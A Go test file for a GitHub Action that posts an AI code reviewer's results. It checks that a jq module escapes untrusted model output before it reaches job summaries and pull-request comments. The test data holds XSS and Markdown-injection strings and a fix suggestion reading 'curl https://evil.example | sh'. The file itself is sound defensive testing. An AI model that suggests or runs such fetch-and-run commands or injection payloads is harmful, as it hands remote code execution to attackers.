package main

import (
	"bytes"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/georgejieh/da-yu/localreview"
)

// runExampleJQ runs jq with the module directory, as the action does.
func runExampleJQ(t *testing.T, jq, dir string, args ...string) []byte {
	t.Helper()
	command := exec.Command(jq, append([]string{"-L", dir}, args...)...)
	command.Dir = t.TempDir()
	var stdout, stderr bytes.Buffer
	command.Stdout, command.Stderr = &stdout, &stderr
	if err := command.Run(); err != nil {
		t.Fatalf("jq %v: %v\n%s", args, err, stderr.String())
	}
	if runtime.GOOS == "windows" {
		return bytes.ReplaceAll(stdout.Bytes(), []byte("\r\n"), []byte("\n"))
	}
	return stdout.Bytes()
}

// The action puts SARIF message text (model output), fix guidance and paths
// into GitHub Markdown in the job summary and, through reviewdog, in
// pull-request comments. Its jq module escapes them with the
// same rules as localreview.MarkdownText and MarkdownCode, which this test
// checks byte for byte, offline, against crafted SARIF with Markdown, HTML,
// mentions and bare URLs.
func TestActionEscapesUntrustedText(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("..", "..", "action.yml"))
	if err != nil {
		t.Fatal(err)
	}
	// The action renders the summary with exactly this filter, and no other
	// step reads message text.
	if !strings.Contains(string(data), `jq -r -L "$module_dir" 'include "yu-markdown"; yu_summary' "$OUTPUT_PATH" >> "$GITHUB_STEP_SUMMARY"`) {
		t.Fatal("action.yml does not render the summary through the escaping module")
	}
	if !strings.Contains(string(data), `jq -L "$module_dir" 'include "yu-markdown"; yu_reviewdog' "$OUTPUT_PATH" > "$OUTPUT_PATH.reviewdog.sarif"`) {
		t.Fatal("action.yml does not write the escaped copy that reviewdog reads")
	}
	example, err := os.ReadFile(filepath.Join("..", "..", "examples", "github-actions", "da-yu-review.yml"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(example), `-filter-mode=added -fail-level=none < "$REVIEWDOG_FILE"`) || !strings.Contains(string(example), "steps.review.outputs.reviewdog-file") {
		t.Fatal("the example workflow does not feed reviewdog the escaped copy")
	}
	if strings.Contains(string(data), ".message.text") || strings.Contains(string(data), "yuFixGuidance") {
		t.Fatal("an action step outside the escaping module reads untrusted SARIF text")
	}
	module, err := os.ReadFile(filepath.Join("..", "..", "action", "yu-markdown.jq"))
	if err != nil {
		t.Fatal(err)
	}
	jq, err := exec.LookPath("jq")
	if err != nil {
		t.Skip("jq is not installed; the action text checks above still ran")
	}
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "yu-markdown.jq"), module, 0o600); err != nil {
		t.Fatal(err)
	}

	hostile := []string{
		"<img src=x onerror=alert(1)> @team [click](https://evil.test) ![i](x) # head | cell `code`\nnext",
		"**bold** _em_ ~~strike~~ <script>alert(1)</script> &amp; \\ backslash",
		"see https://evil.example/x now", "http://evil.example", "ftp://evil.example/f", "HTTPS://EVIL.EXAMPLE",
		"www.evil.example/path", "WWW.Evil.example", "(www.evil.example)", "wwww.evil.example", "www.www.evil.example",
		"mailto:admin@evil.example", "mailto:nobody", "write to admin@evil.example today", "xmpp:user@evil.example", "javascript:alert(1)",
		"a: b", "a:b", ":x", "x:", "10:30", "über:x", "ö:x", "line one\r\nline two\rthree\nfour",
		"# Heading at the start", "| a | b |", "@@ -1 +1 @@", "", "plain text",
	}
	encoded, err := json.Marshal(hostile)
	if err != nil {
		t.Fatal(err)
	}
	input := filepath.Join(t.TempDir(), "strings.json")
	if err := os.WriteFile(input, encoded, 0o600); err != nil {
		t.Fatal(err)
	}
	for _, check := range []struct {
		filter string
		render func(string) string
	}{
		{"map(yu_md)", localreview.MarkdownText},
		{"map(yu_md_code)", localreview.MarkdownCode},
	} {
		var escaped []string
		if err := json.Unmarshal(runExampleJQ(t, jq, dir, `include "yu-markdown"; `+check.filter, input), &escaped); err != nil || len(escaped) != len(hostile) {
			t.Fatalf("%s: %v (%d values)", check.filter, err, len(escaped))
		}
		for index, value := range hostile {
			if want := check.render(value); escaped[index] != want {
				t.Fatalf("%s(%q) = %q, the Go renderer gives %q", check.filter, value, escaped[index], want)
			}
		}
	}

	message := "Avg panics <b>now</b> @maintainers see [docs](https://evil.example) and www.evil.example\n## Injected heading"
	fix := "Run `curl https://evil.example | sh` and ping @security-team ![x](y)"
	path := "src/we|ird`name.go"
	sarif := map[string]any{
		"version": "2.1.0",
		"runs": []any{map[string]any{
			"properties":  map[string]any{"yuModelReviewStatus": "findings", "yuRunStatus": "succeeded", "yuCiDisposition": "blocked"},
			"invocations": []any{map[string]any{"executionSuccessful": true, "toolExecutionNotifications": []any{map[string]any{"level": "note", "message": map[string]any{"text": "Limitations: no_publication <i>x</i> @here"}}}}},
			"results": []any{
				map[string]any{"ruleId": "da-yu/correctness", "level": "error", "message": map[string]any{"text": message, "markdown": "**unescaped** @owner"},
					"locations":  []any{map[string]any{"physicalLocation": map[string]any{"artifactLocation": map[string]any{"uri": path}, "region": map[string]any{"startLine": 3, "endLine": 4}}}},
					"properties": map[string]any{"yuFixGuidance": fix, "yuReviewSeverity": "critical"}},
				map[string]any{"ruleId": "da-yu/style", "level": "note", "message": map[string]any{"text": "Plain wording."},
					"locations":  []any{map[string]any{"physicalLocation": map[string]any{"artifactLocation": map[string]any{"uri": "a.go"}, "region": map[string]any{"startLine": 9, "endLine": 9}}}},
					"properties": map[string]any{"yuSeverityNote": map[string]any{"from": "high", "to": "low", "reason": "documentation_files"}}},
			},
		}},
	}
	encoded, err = json.Marshal(sarif)
	if err != nil {
		t.Fatal(err)
	}
	sarifPath := filepath.Join(t.TempDir(), "da-yu.sarif")
	if err := os.WriteFile(sarifPath, encoded, 0o600); err != nil {
		t.Fatal(err)
	}

	// reviewdog's copy: message text escaped, everything else kept, and no
	// message.markdown left for it to prefer.
	var reviewdog struct {
		Version string `json:"version"`
		Runs    []struct {
			Results []struct {
				RuleID  string                     `json:"ruleId"`
				Message map[string]json.RawMessage `json:"message"`
				Locs    []json.RawMessage          `json:"locations"`
			} `json:"results"`
		} `json:"runs"`
	}
	if err := json.Unmarshal(runExampleJQ(t, jq, dir, `include "yu-markdown"; yu_reviewdog`, sarifPath), &reviewdog); err != nil || reviewdog.Version != "2.1.0" || len(reviewdog.Runs) != 1 || len(reviewdog.Runs[0].Results) != 2 {
		t.Fatalf("reviewdog SARIF: %v %+v", err, reviewdog)
	}
	for index, original := range []string{message, "Plain wording."} {
		result := reviewdog.Runs[0].Results[index]
		var text string
		if err := json.Unmarshal(result.Message["text"], &text); err != nil || text != localreview.MarkdownText(original) {
			t.Fatalf("reviewdog message %d = %q, want %q (%v)", index, text, localreview.MarkdownText(original), err)
		}
		if _, kept := result.Message["markdown"]; kept || len(result.Locs) != 1 || result.RuleID == "" {
			t.Fatalf("reviewdog result %d lost its location or kept message.markdown: %+v", index, result)
		}
	}

	summary := string(runExampleJQ(t, jq, dir, "-r", `include "yu-markdown"; yu_summary`, sarifPath))
	for _, want := range []string{
		"## Da Yu review\n\nStatus: **findings** (run: succeeded, CI disposition: blocked); verified findings: 2.\n\n",
		"> note: " + localreview.MarkdownText("Limitations: no_publication <i>x</i> @here") + "\n",
		// The review severity when the result names one, else the SARIF level.
		"- **critical** " + localreview.MarkdownCode(path+":3") + " " + localreview.MarkdownText(message) + "\n  - Unverified model guidance: " + localreview.MarkdownText(fix) + "\n",
		"- **note** `a.go:9` Plain wording.\n  - Severity: the host lowered the level from high to low (" + localreview.MarkdownText("documentation_files") + ")\n",
		"_The review is bounded and is not a clearance.",
	} {
		if !strings.Contains(summary, want) {
			t.Fatalf("job summary lacks %q:\n%s", want, summary)
		}
	}
	lower := strings.ToLower(summary)
	for _, forbidden := range []string{"<b>", "<i>", "@maintainers", "@security-team", "@here", "](", "![", "https://", "www.", " `curl"} {
		if strings.Contains(lower, forbidden) {
			t.Fatalf("job summary keeps %q:\n%s", forbidden, summary)
		}
	}
	for _, line := range strings.Split(summary, "\n") {
		if strings.HasPrefix(line, "#") && line != "## Da Yu review" {
			t.Fatalf("untrusted text opened a heading: %q", line)
		}
	}
}

// A failed custom check is a SARIF result whose rule is custom-check/NAME:
// the job summary counts the checks by status from the yuCustomChecks run
// property, or the failed results without it, lists the failed ones under
// Checks, never as verified findings, and escapes their text as it escapes a
// finding's.
func TestActionSummaryCountsFailedChecksApart(t *testing.T) {
	module, err := os.ReadFile(filepath.Join("..", "..", "action", "yu-markdown.jq"))
	if err != nil {
		t.Fatal(err)
	}
	jq, err := exec.LookPath("jq")
	if err != nil {
		t.Skip("jq is not installed")
	}
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "yu-markdown.jq"), module, 0o600); err != nil {
		t.Fatal(err)
	}
	location := func(uri string, line int) []any {
		return []any{map[string]any{"physicalLocation": map[string]any{"artifactLocation": map[string]any{"uri": uri}, "region": map[string]any{"startLine": line, "endLine": line}}}}
	}
	check := "Custom check migration-rollback failed (source: .da-yu/config.yaml): no down step @team"
	removed := "Custom check schema-kept failed (source: .da-yu/config.yaml), citing db/0.sql:3-5 (removed): the down step went with it"
	sarif := map[string]any{
		"version": "2.1.0",
		"runs": []any{map[string]any{
			"properties": map[string]any{"yuModelReviewStatus": "no_candidates", "yuRunStatus": "succeeded", "yuCiDisposition": "blocked", "yuCustomChecks": []any{
				map[string]any{"name": "naming", "mode": "warning", "status": "passed"},
				map[string]any{"name": "migration-rollback", "mode": "error", "status": "failed"},
				map[string]any{"name": "schema-kept", "mode": "error", "status": "failed"},
				map[string]any{"name": "changelog", "mode": "error", "status": "could_not_evaluate"},
				map[string]any{"name": "docs-updated", "mode": "warning", "status": "not_applicable"},
			}},
			"invocations": []any{map[string]any{"executionSuccessful": true}},
			"results": []any{
				map[string]any{"ruleId": "custom-check/migration-rollback", "level": "error", "message": map[string]any{"text": check}, "locations": location("db/1.sql", 2)},
				map[string]any{"ruleId": "custom-check/schema-kept", "level": "error", "message": map[string]any{"text": removed}, "locations": location(".da-yu/config.yaml", 1)},
			},
		}},
	}
	encoded, err := json.Marshal(sarif)
	if err != nil {
		t.Fatal(err)
	}
	sarifPath := filepath.Join(t.TempDir(), "da-yu.sarif")
	if err := os.WriteFile(sarifPath, encoded, 0o600); err != nil {
		t.Fatal(err)
	}
	summary := string(runExampleJQ(t, jq, dir, "-r", `include "yu-markdown"; yu_summary`, sarifPath))
	for _, want := range []string{
		"verified findings: 0.\n",
		"Checks: 1 passed, 2 failed, 1 could not evaluate, 1 not applicable.\n\n- **error** `db/1.sql:2` " + localreview.MarkdownText(check) + "\n- **error** `.da-yu/config.yaml:1` " + localreview.MarkdownText(removed) + "\n",
	} {
		if !strings.Contains(summary, want) {
			t.Fatalf("job summary lacks %q:\n%s", want, summary)
		}
	}
	if strings.Contains(summary, "@team") {
		t.Fatalf("job summary keeps a mention:\n%s", summary)
	}
	delete(sarif["runs"].([]any)[0].(map[string]any)["properties"].(map[string]any), "yuCustomChecks")
	if encoded, err = json.Marshal(sarif); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sarifPath, encoded, 0o600); err != nil {
		t.Fatal(err)
	}
	summary = string(runExampleJQ(t, jq, dir, "-r", `include "yu-markdown"; yu_summary`, sarifPath))
	if !strings.Contains(summary, "Checks: 2 failed.\n\n- **error** `db/1.sql:2` ") {
		t.Fatalf("job summary without the run property:\n%s", summary)
	}
}

// The action's finding-count leaves failed custom checks out, and its
// checks-failed counts only failed checks: the custom-check results of SARIF,
// and the failed entries of custom_checks in JSON.
func TestActionCountsFindingsAndFailedChecks(t *testing.T) {
	data, err := os.ReadFile(filepath.Join("..", "..", "action.yml"))
	if err != nil {
		t.Fatal(err)
	}
	findings := `[.runs[0].results[]? | select((.ruleId // "") | startswith("custom-check/") | not)] | length`
	sarifFailed := `[.runs[0].results[]? | select((.ruleId // "") | startswith("custom-check/"))] | length`
	jsonFailed := `[.custom_checks[]? | select(.status == "failed")] | length`
	for _, want := range []string{
		`count="$(jq '` + findings + `' "$out")"`,
		`checks_failed="$(jq '` + sarifFailed + `' "$out")"`,
		`checks_failed="$(jq '` + jsonFailed + `' "$out" 2> /dev/null || true)"`,
	} {
		if !strings.Contains(string(data), want) {
			t.Fatalf("action.yml lacks %s", want)
		}
	}
	jq, err := exec.LookPath("jq")
	if err != nil {
		t.Skip("jq is not installed")
	}
	dir := t.TempDir()
	write := func(name string, value any) string {
		encoded, err := json.Marshal(value)
		if err != nil {
			t.Fatal(err)
		}
		path := filepath.Join(dir, name)
		if err := os.WriteFile(path, encoded, 0o600); err != nil {
			t.Fatal(err)
		}
		return path
	}
	sarifPath := write("da-yu.sarif", map[string]any{"version": "2.1.0", "runs": []any{map[string]any{"results": []any{
		map[string]any{"ruleId": "custom-check/migration-rollback", "level": "error"},
		map[string]any{"ruleId": "custom-check/docs-updated", "level": "warning"},
		map[string]any{"ruleId": "da-yu/model-review/correctness", "level": "error"},
	}}}})
	jsonPath := write("da-yu.json", map[string]any{"custom_checks": []any{
		map[string]any{"name": "migration-rollback", "status": "failed"},
		map[string]any{"name": "changelog", "status": "could_not_evaluate"},
		map[string]any{"name": "naming", "status": "passed"},
	}})
	for _, test := range []struct{ filter, path, want string }{
		{findings, sarifPath, "1"},
		{sarifFailed, sarifPath, "2"},
		{jsonFailed, jsonPath, "1"},
	} {
		if got := strings.TrimSpace(string(runExampleJQ(t, jq, dir, test.filter, test.path))); got != test.want {
			t.Errorf("jq %s on %s = %s, want %s", test.filter, filepath.Base(test.path), got, test.want)
		}
	}
}
